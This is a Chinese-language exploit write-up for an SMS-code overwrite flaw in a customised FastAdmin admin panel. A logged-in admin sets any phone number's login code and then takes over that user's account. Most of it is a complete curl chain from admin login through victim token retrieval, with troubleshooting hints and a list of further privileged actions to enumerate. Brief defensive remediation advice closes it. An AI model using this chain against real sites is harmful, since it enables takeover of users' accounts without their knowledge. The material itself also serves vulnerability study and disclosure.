# FastAdmin 后台 /users/index/tool `route=set_sms_code`：改写任意手机号短信验证码 → 免短信接管

## 0. 一句话

后台工具接口只校验「已登录」，`content=<手机号>&route=set_sms_code&sms_code=<4位>` 就返回「设置成功」，
该码立刻被前台 `/api/v1/sms_login` 接受。**不需要真实收短信**即可为任意已注册手机号换出可用 token。

## 1. 漏洞位置与判据

- 入口：`https://<TARGET>/<ADMIN_ENTRY>.php/users/index/tool`
  - `<ADMIN_ENTRY>.php` 是 FastAdmin 安装时随机化的后台入口文件名。
  - `users` 为二开会员管理控制器，`tool` 是通用的「管理员特权动作」路由。
- 请求体（form-urlencoded，**不要发 JSON**，ThinkPHP 的 post() 不解析 JSON 体会落到参数为空分支）：

```
content=<手机号>&route=set_sms_code&sms_code=<4位数字>
```

- 成功回显：HTML 片段含「设置成功」，典型形如

```html
<p class="token-line">…设置成功…</p>
```

- 失败形态：
  - `302 → /<ADMIN_ENTRY>.php/index/login` 或正文「请登录后操作」→ 没落到持有会话的那个后端节点（多节点本地 session），重试即可。
  - `404` → 入口名不对，或目标是没有该二开模块的原版 FastAdmin。

## 2. 完整复现链（curl，五步）

变量：`TARGET` / `ADMIN_ENTRY` / `ADMIN` / `ADMIN_PASS` / `VICTIM_MOBILE` / `CODE`。

### Step1 取后台登录页的 `__token__`

```bash
curl -sS --noproxy '*' -c ck.txt \
  "https://$TARGET/$ADMIN_ENTRY.php/index/login" -o login.html
TOK=$(grep -oP 'name="__token__" value="\K[^"]+' login.html)
```

### Step2 登录后台

```bash
curl -sS --noproxy '*' -b ck.txt -c ck.txt -X POST \
  "https://$TARGET/$ADMIN_ENTRY.php/index/login" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "username=$ADMIN" \
  --data-urlencode "password=$ADMIN_PASS" \
  --data-urlencode "__token__=$TOK" \
  -d 'keep=1'
```

成功回显：

```json
{"code":1,"msg":"登录成功!","data":{"id":2,"username":"admin2"}}
```

> 后台是**多后端节点 + 节点本地 session**，单次请求可能落到没有会话的节点；拿到 `302` 或「请登录后操作」就重发。

### Step3 改写目标手机号的验证码（核心原语）

```bash
curl -sS --noproxy '*' -b ck.txt -X POST \
  "https://$TARGET/$ADMIN_ENTRY.php/users/index/tool" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -d "content=$VICTIM_MOBILE&route=set_sms_code&sms_code=$CODE"
```

成功回显：

```html
<p class="token-line">…设置成功…</p>
```

### Step4 用该码走前台短信登录

```bash
curl -sS --noproxy '*' -X POST "https://$TARGET/api/v1/sms_login" \
  -d "mobile=$VICTIM_MOBILE&smscode=$CODE"
```

成功回显：

```json
{"code":200,"msg":"登录成功","time":"…","data":{"token":"<TOKEN>"}}
```

### Step5 验证 token 是完整可用会话（接管闭环，必做）

```bash
curl -sS --noproxy '*' "https://$TARGET/api/v1/my" -H "token: <TOKEN>"
```

```json
{"code":200,"msg":"ok","data":{"uid":"…","mobile":"<VICTIM_MOBILE>",…}}
```

`data.mobile` 与目标号一致 + `uid` 有值 ⇒ 是该用户的真实会话，不是空壳 token。

## 3. 为什么成立（缺的校验）

| 本该有的控制 | 实际 |
|---|---|
| 操作者角色/权限粒度（谁能改别人的码） | 只要后台登录态，任意管理员（含低权运营号）都能改 |
| 手机号归属校验（只能给自己改） | 无，`content` 直接就是目标号 |
| 二次确认 / 操作者 OTP / 审计留痕 | 无 |
| 验证码一次性 / 有效期 | 码本身一次性，但**可无限次重新设定**，等于永久万能码 |
| 验证码与发码动作绑定（须先 sendsms） | 不绑定，跳过发码直接入库 |

即：`set_sms_code` 把「发码」这一步变成了管理员可直接写值，短信通道整体被旁路。

## 4. 失败时常见原因

1. **302 / 「请登录后操作」**：多节点本地 session，请求落到了别的节点 → 重发/重登；有 `--resolve` 或直连后端 IP 的能力时优先固定节点。
2. **设置成功但 sms_login 回「验证码错误」**：① 该手机号未注册（sms_login 只对已注册号签 token）；② 登录接口读的是另一套存储（说明改码接口与登录接口未共用 `fa_sms` 表，此路不通）。
3. **同码重放失败**：`sms_login` 消费掉码后返回「验证码错误」是**正常现象**，不是漏洞不成立；重新执行 Step3 设定新码即可。
4. **404 / 空响应**：后台入口文件名错，或目标为原版 FastAdmin（无此二开 `users` 模块）。
5. **本机代理干扰**：必须 `--noproxy '*'`，代理按 Host 分流会落到别的后端，出现假阴性/假回显。

## 5. 横向扩展（同控制器同路由）

FastAdmin 二开的 `tool` 路由通常是一张「管理员特权动作表」，`route=` 换值就是换动作。拿到一个后台会话后值得枚举：
`set_sms_code` / `reset_password` / `set_pay_password` / `set_status` / `set_money` / `set_parent` / `set_level` 等，
判据统一是「返回成功文案 + 前台接口行为随之改变」。

## 6. 处置建议（给防守方）

- `users/index/tool` 加操作者角色白名单 + 二次口令，禁止跨手机号改码；
- 验证码写入必须与「该号刚刚请求过发码」强绑定（一次性 nonce）；
- 敏感动作全量审计（操作者 uid、目标手机号、IP、时间）。